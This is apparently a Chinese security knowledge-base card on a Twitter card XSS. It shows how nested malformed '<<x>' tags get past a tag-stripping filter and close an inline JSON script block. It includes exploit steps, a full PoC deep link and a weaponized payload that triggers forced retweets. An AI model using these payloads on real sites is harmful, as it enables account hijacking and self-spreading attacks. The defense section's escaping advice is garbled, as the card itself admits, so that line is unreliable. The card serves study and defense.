---
id: web-generic-xss-inline-json-script-close-nested-malformed-tag-strip-bypass
title: 内联 JSON 脚本上下文 XSS：text 进 default_composer_text，用 <<x> 哑标签绕过 HTML 标签剥离拼出 </script> 与任意标签
type: scenario
domain: web
path: web/generic/xss
technique: inline-json-script-close-tagstrip-nested-malformed-tag-bypass
tags:
- xss
- filter-bypass
- html-parser
- script-tag-breakout
- json-in-script
- csp-nonce
- stored-xss
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T16:04:24+08:00'
  notes: 已对照原文与图 01（Twitter 卡片 Send a private message 截图）核对：深链 text 进内联 script type=text/twitter-cards-serialization JSON 的 default_composer_text，引号转义/去标签/300 字符限制、<</<x>/script/test000> 经剥离变 </script/test000>、最终 payload <<x> 哑标签拼出 </script>/<iframe>/<script> 与原文一致；无 CVE、无版本；dedup rec=new 非同链。小瑕疵：防御节“把 < 转义为 <”疑应为 \u003c，不影响结论。
url: /docs/web/generic/xss/web-generic-xss-inline-json-script-close-nested-malformed-tag-strip-bypass/
draft: false
kb_aliases:
- 内联 JSON 脚本闭合 XSS
- HTML 标签剥离过滤绕过
- </script> 闭合 JSON 字符串
- 嵌套畸形标签绕过标签过滤
- 哑标签 <<x> 绕过
- Twitter 卡片 text 参数 XSS
---

## 一句话结论

深链参数 `text` 被渲染进 Twitter 卡（`/i/cards/tfw/v1/<id>` iframe）里的内联 `<script type="text/twitter-cards-serialization">` JSON 对象 `default_composer_text` 键（引号被转义、HTML 标签会被剥离、300 字符限制）；利用 HTML 解析器「`</script` 后跟空白/`/`/`>` 即闭合脚本块，无论是否在 JS 字符串里」的规则，用嵌套畸形标签（如 `<</<x>/script/test000>` 经标签剥离后变为 `</script/test000>`）绕过标签剥离过滤器，即可闭合脚本块并在 HTML 上下文注入任意标签（原文最终 payload 用 `<<x>` 哑标签拼出 `</script>`、`<iframe>`、`<script>`），打掉「引号转义 + 去标签」的 XSS 防护。

## 原理

- **入口**：欢迎消息深链 `https://twitter.com/messages/compose?recipient_id=<id>&welcome_message_id=<id>&text=<payload>` 以 Twitter 卡形式呈现——卡是 `https://twitter.com/i/cards/tfw/v1/<id>` 的同源 iframe（非 sandbox，可访问同源 DOM）。`text` 参数作为 JSON 值写入内联脚本：
  ```html
  <script type="text/twitter-cards-serialization">
    { "card": { ..., "default_composer_text": "<text 参数>", ... } }
  </script>
  ```
- **防护与限制**：单引号/双引号分别转义（`\’`/`\”`）；HTML 标签被剥离（`a</script>b` → `ab`）；payload 限 300 字符；CSP 限制内联脚本（卡片 CSP `script-src 'nonce-...' https://twitter.com https://*.twimg.com ...`，无 `'unsafe-inline'`），事件处理器也会被 CSP 拦。
- **HTML 脚本闭合规则**：`</script` 出现在 script 块内任意位置（字符串、注释、正则中均算）即终止脚本块——所以关键是用标签剥离后仍能产出字面 `</script`。
- **标签剥离过滤器绕过**：过滤器像 HTML 那样识别并删掉 `<...>` 形式的标签，但对嵌套畸形写法处理不一致：
  - 基础 payload：`</script><svg onload=alert()>`（被剥离）；
  - 绕过 payload：`<</<x>/script/test000><</<x>svg onload=alert()></><script>1<\x>2`
  - 剥离后变为：`</script/test000><svg onload=alert()>`——不配对的 `<` 与嵌套伪标签使过滤器删掉部分片段后，剩下的字面拼成合法闭合标签 `</script/test000>`（`</script` 后跟 `/` 合法）和 `<svg onload=...>`。
  - 原文最终武器化 payload 用 `<<x>` 哑标签：`<<x>/script>` → `</script>`、`<<x>iframe ...>` → `<iframe ...>`、`<<x>/iframe>` → `</iframe>`、`<<x>script ...>` → `<script ...>`。
- **后续依赖**：闭合后虽有 HTML 注入，但内联脚本/`onload` 被 CSP 挡住，需再走白名单 `*.twimg.com` JSONP 绕过 CSP（见关联卡）。

## 触发条件

- 目标页面把用户输入以 JSON 字符串形式嵌入内联 `<script>`（如序列化卡片/状态对象），只做引号转义；
- 存在会删除「像标签」片段的 HTML 标签剥离过滤（非严格转义），且对嵌套畸形标签处理有缺陷；
- payload 长度受限（原文 300 字符，需要精简）；
- 页面 CSP 可能阻止内联执行，需搭配 CSP 绕过才能执行 JS（仅 HTML 注入可做 UI 伪造/钓鱼）。

## 利用步骤

1. 确认注入点：`text` 参数被原样（仅引号转义）放进 `default_composer_text` 这条内联 JSON 字符串；
2. 确认过滤器行为：引号被转义、`<tag>` 被剥离；
3. 构造嵌套畸形标签绕过：`<</<x>/script/test000><</<x>svg onload=alert()></><script>1<\x>2` → 观察输出是否变为 `</script/test000><svg onload=alert()>`；
4. 用 `<<x>` 哑标签拼出完整武器化 payload（注意 300 字符限制），闭合脚本块后注入同源 iframe/script 标签：
   - `<<x>/script><<x>iframe id=__twttr src=/intent/retweet?tweet_id=1114986988128624640><<x>/iframe><<x>script src=//syndication.twimg.com/timeline/profile?callback=__twttr/alert;user_id=12><<x>/script><<x>script src=//syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12>`
5. 访问/分享该深链，卡片 iframe 渲染时触发（再经 JSONP 白名单绕过 CSP 执行）。

## PoC

```
https://twitter.com/messages/compose?recipient_id=988260476659404801&welcome_message_id=988274596427304964&text=%3C%3Cx%3E/script%3E%3C%3Cx%3Eiframe%20id%3D__twttr%20src%3D/intent/retweet%3Ftweet_id%3D1114986988128624640%3E%3C%3Cx%3E/iframe%3E%3C%3Cx%3Escript%20src%3D//syndication.twimg.com/timeline/profile%3Fcallback%3D__twttr/alert%3Buser_id%3D12%3E%3C%3Cx%3E/script%3E%3C%3Cx%3Escript%20src%3D//syndication.twimg.com/timeline/profile%3Fcallback%3D__twttr/frames%5B0%5D.retweet_btn_form.submit%3Buser_id%3D12%3E
```

`text` 解码后：

```text
<<x>/script><<x>iframe id=__twttr src=/intent/retweet?tweet_id=1114986988128624640><<x>/iframe><<x>script src=//syndication.twimg.com/timeline/profile?callback=__twttr/alert;user_id=12><<x>/script><<x>script src=//syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12>
```

标签剥离绕过的最小验证（原文）：

```text
输入: <</<x>/script/test000><</<x>svg onload=alert()></><script>1<\x>2
输出: </script/test000><svg onload=alert()>
```

## 变体与关联

- 变体：任何把用户输入塞进内联 `<script>` JSON 字符串、只转义引号并做"删标签"过滤的场景都适用；绕过方式不限于 `<</<x>…>`，核心是「找到过滤器删标签与浏览器解析标签的口径差异（不配对 `<`、嵌套伪标签、`</script/xxx>` 合法结束标记）」。
- 关联：[[web-generic-xss-split-script-end-tag-across-params-filter-bypass]]（把 `</script//>` 跨参数拆分绕过 `<.*>` 过滤的同类思路）、[[web-generic-xss-script-tag-html-comment-double-escape]]（script data 双转义重解析）；后续 CSP 绕过见 [[web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass]]，传播与 OAuth 利用见 [[web-generic-xss-worm-same-origin-iframe-form-submit-retweet-oauth-csrf]]。
- 边界：若过滤器做 HTML 实体转义（而非剥离）或删除裸 `<`、`/script` 字样，该绕过失效；CSP 未绕过时只能 HTML 注入（需搭配白名单 JSONP 才能执行 JS）。

## 检测与防御

- 修复：内联脚本中序列化 JSON 时把 `<` 转义为 `<`（或 `<\/`），并统一使用 HTML 实体编码输出，不要依赖"标签剥离"这种与解析器口径不一致的黑名单；对 JSON 中的 `<`/`>`/`&`/引号做完整厂商转义。
- 检测：输入中出现 `<</`、`<<x>`、`</script/`、`\x3c/script`、`<svg onload` 等畸形/嵌套标签特征；WAF 规则覆盖「嵌套畸形标签」而不只匹配 `<[a-z]+>`；监控 300 字符以内含多个 `<<` 的深链参数。
- 防御补充：CSP 用 nonce/hash + `strict-dynamic` 并收紧 `script-src` 白名单（避免 `*.twimg.com` 通配）；不把用户输入以未转义 JSON 放进内联脚本。
